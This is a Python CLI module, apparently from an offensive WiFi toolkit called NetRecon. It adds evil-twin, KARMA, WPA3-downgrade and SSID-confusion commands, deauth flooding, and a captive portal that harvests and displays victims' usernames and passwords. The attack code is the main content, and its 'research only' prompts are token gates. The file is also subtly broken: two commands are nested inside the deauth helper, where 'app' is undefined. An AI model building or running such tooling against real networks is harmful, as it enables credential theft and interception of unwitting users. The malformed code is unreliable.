"""
NetRecon — Evil Twin & KARMA CLI additions
Appended to wifi command group: evil-twin, karma subcommands.
"""

from __future__ import annotations
import time
import threading
from typing import Optional

import typer
from typing_extensions import Annotated
from rich import box
from rich.live import Live
from rich.panel import Panel
from rich.table import Table

from netrecon.utils.console import (
    console, make_table, print_error, print_info,
    print_section, print_success, print_warning, confirm_action,
)
from netrecon.utils.root_check import require_root


def _build_evil_twin_panel(ap, portal, elapsed: float) -> Panel:
    """Rich live panel for active Evil Twin session."""
    t = Table(box=box.SIMPLE, show_header=False, padding=(0, 2))
    t.add_column("Field", style="bright_cyan", no_wrap=True)
    t.add_column("Value", style="white")

    t.add_row("SSID",      ap.ssid)
    t.add_row("Channel",   str(ap.channel))
    t.add_row("Interface", ap.interface)
    t.add_row("Security",  ap.security.upper())
    t.add_row("Elapsed",   f"{elapsed:.0f}s")
    t.add_row("Clients",   str(len(ap.clients)))

    if ap.clients:
        for c in ap.clients[-5:]:
            t.add_row("  →", f"[green]{c['mac']}[/green]  [dim]{c.get('ip','—')}  {c['time']}[/dim]")

    if portal:
        t.add_row("Captive Portal", f"[green]✔ Active :{portal.port}[/green]")
        t.add_row("Creds Caught",   f"[bold red]{portal.count()}[/bold red]")
        for c in portal.get_creds()[-3:]:
            t.add_row(
                "  🔑",
                f"[yellow]{c['username']}[/yellow]:[bright_red]{c['password']}[/bright_red]  [dim]{c['ip']}[/dim]",
            )

    return Panel(
        t,
        title="[bold bright_cyan]👿 Evil Twin AP — NetRecon v2.0[/bold bright_cyan]",
        border_style="bright_cyan",
        padding=(1, 2),
    )


def register_evil_twin_commands(app: typer.Typer) -> None:
    """Register evil-twin and karma subcommands onto the wifi Typer app."""

    # ── `netrecon wifi evil-twin` ─────────────────────────────────────────────

    @app.command("evil-twin")
    def evil_twin(
        ssid: Annotated[Optional[str], typer.Option("--ssid", "-s",
            help="SSID to broadcast. Omit when --clone is used.")] = None,
        channel: Annotated[int, typer.Option("--channel", "-c",
            help="WiFi channel (1-14).")] = 6,
        interface: Annotated[str, typer.Option("-i", "--interface",
            help="AP-capable interface (NOT the monitor interface).")] = "wlan1",
        security: Annotated[str, typer.Option("--security",
            help="AP security: open or wpa2.")] = "open",
        password: Annotated[str, typer.Option("--password",
            help="WPA2 PSK (required if --security wpa2).")] = "",
        clone: Annotated[Optional[str], typer.Option("--clone",
            help=(
                "Clone a real AP's BSSID. Looks up SSID/channel from scan.\n\n"
                "Example: --clone AA:BB:CC:DD:EE:FF"
            ))] = None,
        captive_portal: Annotated[bool, typer.Option("--captive-portal",
            help="Launch captive portal to harvest credentials.")] = False,
        template: Annotated[str, typer.Option("--template",
            help="Portal template: default, hotel, coffee, custom.")] = "default",
        deauth: Annotated[bool, typer.Option("--deauth",
            help="Continuously deauth clients from the real AP.")] = False,
        ap_bssid: Annotated[Optional[str], typer.Option("--ap-bssid",
            help="Real AP BSSID (required with --deauth).")] = None,
        mon_iface: Annotated[str, typer.Option("--mon-iface",
            help="Monitor interface for deauth.")] = "wlan0mon",
        session_dir: Annotated[str, typer.Option("--session-dir")] = "output/sessions/evil_twin",
        custom_html: Annotated[Optional[str], typer.Option("--custom-html",
            help=(
                "Path to a custom HTML file to use as captive portal.\n\n"
                "Example: --custom-html /home/user/my_portal.html\n"
                "Automatically sets --captive-portal and --template custom."
            ))] = None,
    ):
        """👿 Launch a rogue AP (Evil Twin) that mimics a legitimate network.

        \b
        EXAMPLES
          Open AP:
            sudo netrecon --cli wifi evil-twin --ssid "FreeWifi" --channel 6 -i wlan1

          WPA2 AP:
            sudo netrecon --cli wifi evil-twin --ssid "HomeNet" --security wpa2 --password abc12345

          Clone + captive portal (hotel theme):
            sudo netrecon --cli wifi evil-twin --clone AA:BB:CC:DD:EE:FF -i wlan1 \\
                          --captive-portal --template hotel

          Clone + deauth (force reconnect):
            sudo netrecon --cli wifi evil-twin --clone AA:BB:CC:DD:EE:FF -i wlan1 --deauth \\
                          --ap-bssid AA:BB:CC:DD:EE:FF --mon-iface wlan0mon
        """
        require_root()
        from netrecon.modules.evil_twin import EvilTwinAP

        if not ssid and not clone:
            print_error("Provide --ssid or --clone.")
            raise typer.Exit(1)

        if not confirm_action(f"Launch Evil Twin AP on {interface}?"):
            raise typer.Exit(0)

        ap = EvilTwinAP(
            ssid=ssid or "FreeWifi",
            channel=channel,
            interface=interface,
            security=security,
            password=password,
            bssid=clone,
        )

        if clone:
            ap.clone_target(clone, ssid or "FreeWifi", channel)

        # Custom HTML portal overrides template
        if custom_html:
            captive_portal = True
            template = "custom"

        portal = None
        if captive_portal:
            from netrecon.modules.captive_portal import CaptivePortal
            portal = CaptivePortal(
                template=template,
                session_dir=session_dir,
                custom_html_path=custom_html,
            )
            portal.start()
            print_success(f"Captive portal started on :80 (template={template})")

        ap.start()
        print_success(f"Rogue AP '{ap.ssid}' active on {interface} ch{channel}")

        # Deauth loop — stops automatically once target connects to rogue AP
        deauth_stop = threading.Event()
        if deauth and ap_bssid:
            _start_deauth_loop(ap_bssid, mon_iface, stop_event=deauth_stop)

        # Watch for client connection to stop deauth
        def _check_client_connected():
            while not deauth_stop.is_set():
                if ap.clients:
                    print_success(
                        f"Target connected to rogue AP: {ap.clients[-1]['mac']} "
                        "— deauth stopped."
                    )
                    deauth_stop.set()
                time.sleep(1)

        if deauth and ap_bssid:
            threading.Thread(target=_check_client_connected, daemon=True).start()

        start = time.time()
        try:
            with Live(console=console, refresh_per_second=2) as live:
                while ap.is_running():
                    live.update(_build_evil_twin_panel(ap, portal, time.time() - start))
                    time.sleep(0.5)
        except KeyboardInterrupt:
            pass
        finally:
            ap.stop()
            if portal:
                portal.stop()
            _print_et_summary(ap, portal)

    # ── `netrecon wifi karma` ─────────────────────────────────────────────────

    @app.command("karma")
    def karma(
        interface: Annotated[str, typer.Option("-i", "--interface",
            help="Monitor-mode interface (e.g. wlan0mon).")] = "wlan0mon",
        session_dir: Annotated[str, typer.Option("--session-dir")] = "output/sessions/karma",
        duration: Annotated[int, typer.Option("-d", "--duration",
            help="Seconds to run (0 = until Ctrl+C).")] = 0,
    ):
        """📡 KARMA attack — respond to all probe requests with fake beacons.

        \b
        EXAMPLE
          sudo netrecon --cli wifi karma -i wlan0mon
          sudo netrecon --cli wifi karma -i wlan0mon -d 120
        """
        require_root()
        from netrecon.modules.karma_attacker import KARMAAttacker

        karma_a = KARMAAttacker(interface=interface, session_dir=session_dir)
        karma_a.start()

        t = Table(
            title="[bold bright_cyan]📡 KARMA — Probe Monitor[/bold bright_cyan]",
            box=box.ROUNDED, border_style="bright_cyan",
            header_style="bold white on grey23",
        )
        t.add_column("Time",  style="cyan",         width=10)
        t.add_column("SSID",  style="bold bright_green", no_wrap=False)
        t.add_column("Total", style="dim",           width=7)

        deadline = time.time() + duration if duration > 0 else float("inf")
        last_count = 0
        print_info(f"KARMA running on [bold]{interface}[/bold] — Ctrl+C to stop")

        try:
            with Live(t, console=console, refresh_per_second=2):
                while karma_a._running:
                    ssids = karma_a.get_probed_ssids()
                    if len(ssids) != last_count:
                        new_t = Table(
                            title="[bold bright_cyan]📡 KARMA — Probe Monitor[/bold bright_cyan]",
                            box=box.ROUNDED, border_style="bright_cyan",
                            header_style="bold white on grey23",
                        )
                        new_t.add_column("Time",  style="cyan",              width=10)
                        new_t.add_column("SSID",  style="bold bright_green", no_wrap=False)
                        new_t.add_column("Total", style="dim",               width=7)
                        for entry in ssids[-30:]:
                            new_t.add_row(entry["first_seen"], entry["ssid"], str(len(ssids)))
                        t.__dict__.update(new_t.__dict__)
                        last_count = len(ssids)
                    if time.time() >= deadline:
                        break
                    time.sleep(0.5)
        except KeyboardInterrupt:
            pass
        finally:
            karma_a.stop()
            ssids = karma_a.get_probed_ssids()
            print_success(f"KARMA stopped. Captured {len(ssids)} unique SSIDs → {session_dir}/probed_ssids.txt")
            if ssids:
                st = make_table("Probed SSIDs", [("SSID", "key"), ("First Seen", "muted")])
                for entry in ssids:
                    st.add_row(entry["ssid"], entry["first_seen"])
                console.print(st)


def _start_deauth_loop(ap_bssid: str, mon_iface: str, stop_event: Optional[threading.Event] = None) -> None:
    """Launch background deauth flood targeting real AP clients.

    Stops automatically when ``stop_event`` is set (e.g. when target
    connects to rogue AP).
    """
    if stop_event is None:
        stop_event = threading.Event()

    def _loop():
        from netrecon.core.deauth import send_deauth
        while not stop_event.is_set():
            try:
                send_deauth(mon_iface, ap_bssid, "ff:ff:ff:ff:ff:ff", count=5, interval=0.1)
                time.sleep(2)
            except Exception:
                time.sleep(2)

    threading.Thread(target=_loop, daemon=True, name="et-deauth").start()


    # ── `netrecon wifi wpa2-downgrade` ──────────────────────────────────────

    @app.command("wpa2-downgrade")
    def wpa2_downgrade(
        ssid: Annotated[str, typer.Option("--ssid", "-s",
            help="Target SSID to clone as WPA2-only.")] = "HomeWifi",
        bssid: Annotated[Optional[str], typer.Option("--bssid",
            help="Real AP BSSID to copy (important for device trust).")] = None,
        channel: Annotated[int, typer.Option("-c", "--channel",
            help="WiFi channel.")] = 6,
        interface: Annotated[str, typer.Option("-i", "--interface",
            help="AP-capable interface.")] = "wlan1",
        capture_dir: Annotated[str, typer.Option("--capture-dir",
            help="Directory to save captured WPA2 handshakes.")] = "output/captures",
        duration: Annotated[int, typer.Option("-d", "--duration",
            help="Seconds to run (0 = until Ctrl+C).")] = 0,
    ):
        """📉 WPA3 Downgrade — force WPA3-Transition-Mode devices to WPA2.

        Creates a WPA2-only Evil Twin with the same SSID (and optionally BSSID)
        as the real network.  Devices in WPA3-Transition-Mode may fall back to
        WPA2, allowing capture of the 4-way handshake for offline cracking.

        \\b
        HOW IT WORKS
          Most modern routers run WPA3-Transition-Mode (WPA2+WPA3 together).
          If we only offer WPA2, some devices auto-downgrade to WPA2.
          We capture the resulting WPA2 handshake → crack it with hashcat.

        \\b
        EXAMPLES
          sudo netrecon --cli wifi wpa2-downgrade --ssid HomeWifi -c 6 -i wlan1
          sudo netrecon --cli wifi wpa2-downgrade --ssid HomeWifi --bssid AA:BB:CC:DD:EE:FF
        """
        require_root()
        from netrecon.modules.evil_twin import WPA3DowngradeAP

        if not confirm_action(
            f"Launch WPA3 downgrade AP '{ssid}' on {interface}? (research/authorized use only)"
        ):
            raise typer.Exit(0)

        ap = WPA3DowngradeAP(
            ssid=ssid, channel=channel, interface=interface,
            bssid=bssid, capture_dir=capture_dir,
        )

        console.print(Panel(
            f"[bold]SSID:[/bold]        {ssid}\n"
            f"[bold]BSSID:[/bold]       {bssid or 'auto'}\n"
            f"[bold]Channel:[/bold]     {channel}\n"
            f"[bold]Interface:[/bold]   {interface}\n"
            f"[bold]Capture Dir:[/bold] {capture_dir}\n\n"
            "[dim]WPA2-only AP active. Waiting for devices to downgrade… Ctrl+C to stop.[/dim]",
            title="[bold bright_red]📉 WPA3 Downgrade Active[/bold bright_red]",
            border_style="bright_red",
        ))

        ap.start()
        start = time.time()
        deadline = time.time() + duration if duration > 0 else float("inf")

        try:
            with Live(console=console, refresh_per_second=2) as live:
                while ap.is_running():
                    live.update(_build_evil_twin_panel(ap, None, time.time() - start))
                    if time.time() >= deadline:
                        break
                    time.sleep(0.5)
        except KeyboardInterrupt:
            pass
        finally:
            ap.stop()
            if ap.handshake_captured:
                print_success(f"Handshake → {ap.handshake_path}")
                print_info("Crack with: netrecon --cli wifi crack-wpa")
            else:
                print_warning("No handshake captured — try longer duration or deauth clients.")

    # ── `netrecon wifi ssid-confusion` ─────────────────────────────────────

    @app.command("ssid-confusion")
    def ssid_confusion(
        real_bssid: Annotated[str, typer.Option("--real-bssid",
            help="BSSID of the real AP to mimic (AA:BB:CC:DD:EE:FF).")] = "AA:BB:CC:DD:EE:FF",
        real_ssid: Annotated[str, typer.Option("--real-ssid",
            help="Real SSID of the network (for display/logging only).")] = "HomeWifi",
        spoof_ssid: Annotated[str, typer.Option("--spoof-ssid",
            help="SSID to broadcast on the rogue AP (different from real).")] = "FreeWifi",
        channel: Annotated[int, typer.Option("-c", "--channel")] = 6,
        interface: Annotated[str, typer.Option("-i", "--interface")] = "wlan1",
        confirm_research: Annotated[bool, typer.Option("--confirm-research",
            help="Required flag to confirm research/authorized use.")] = False,
    ):
        """🔬 SSID Confusion Attack — CVE-2023-52424 (research only).

        Creates a rogue AP with the same BSSID as the real network but a
        DIFFERENT SSID and weaker security. Exploits the fact that some
        devices trust the BSSID but don't bind authentication to the SSID.

        \\b
        HOW IT WORKS
          Your device remembered 'HomeWifi' by its BSSID (hardware ID).
          We create a fake 'FreeWifi' with the SAME BSSID → open/no-auth.
          The device may auto-connect because it recognizes the BSSID.

        \\b
        REQUIRES
          --confirm-research flag (research/authorized use declaration)

        \\b
        EXAMPLE
          sudo netrecon --cli wifi ssid-confusion \\
            --real-bssid AA:BB:CC:DD:EE:FF --real-ssid HomeWifi \\
            --spoof-ssid FreeWifi -i wlan1 --confirm-research
        """
        require_root()
        from netrecon.modules.evil_twin import SSIDConfusion

        if not confirm_research:
            print_error(
                "This command requires --confirm-research to declare authorized research use.\n"
                "Add: --confirm-research"
            )
            raise typer.Exit(1)

        if not confirm_action(
            f"Launch SSID Confusion on {interface}? (BSSID={real_bssid} → '{spoof_ssid}')"
        ):
            raise typer.Exit(0)

        ap = SSIDConfusion(
            real_bssid=real_bssid, real_ssid=real_ssid,
            spoof_ssid=spoof_ssid, channel=channel, interface=interface,
        )

        console.print(Panel(
            f"[bold]Real BSSID:[/bold]  {real_bssid}\n"
            f"[bold]Real SSID:[/bold]   {real_ssid}\n"
            f"[bold]Spoof SSID:[/bold]  {spoof_ssid} (open)\n"
            f"[bold]Interface:[/bold]   {interface}\n\n"
            "[dim]Rogue AP active with same BSSID, different SSID. Ctrl+C to stop.[/dim]",
            title="[bold bright_red]🔬 SSID Confusion — CVE-2023-52424[/bold bright_red]",
            border_style="bright_red",
        ))

        try:
            ap.start(research=True)
        except PermissionError as e:
            print_error(str(e))
            raise typer.Exit(1)

        start = time.time()
        try:
            with Live(console=console, refresh_per_second=2) as live:
                while ap.is_running():
                    live.update(_build_evil_twin_panel(ap, None, time.time() - start))
                    time.sleep(0.5)
        except KeyboardInterrupt:
            pass
        finally:
            ap.stop()
            _print_et_summary(ap, None)


def _print_et_summary(ap, portal) -> None:
    print_section("Evil Twin Session Summary")
    t = make_table("Session", [("Metric", "key"), ("Value", "value")])
    t.add_row("SSID",    ap.ssid)
    t.add_row("Clients", str(len(ap.clients)))
    if portal:
        t.add_row("Portal Creds", str(portal.count()))
        for c in portal.get_creds():
            t.add_row("  Cred", f"{c['username']} / {c['password']}")
    console.print(t)
